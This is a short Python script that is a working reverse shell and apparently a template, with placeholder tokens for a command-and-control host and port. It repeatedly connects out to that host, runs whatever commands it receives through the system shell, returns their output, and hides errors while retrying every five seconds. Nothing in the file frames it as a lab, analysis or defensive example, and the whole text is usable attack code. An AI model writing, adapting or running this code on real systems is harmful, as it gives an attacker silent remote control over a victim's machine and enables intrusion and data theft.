import socket, subprocess, time

C2_HOST = "__C2_HOST__"
C2_PORT = __C2_PORT__


def main():
    while True:
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.connect((C2_HOST, C2_PORT))
            while True:
                data = s.recv(4096)
                if not data:
                    break
                proc = subprocess.Popen(
                    data.decode("utf-8", errors="ignore"),
                    shell=True,
                    stdout=subprocess.PIPE,
                    stderr=subprocess.STDOUT,
                    stdin=subprocess.PIPE,
                )
                out, _ = proc.communicate()
                s.sendall(out if out else b"\n")
            s.close()
        except Exception:
            pass
        time.sleep(5)


if __name__ == "__main__":
    main()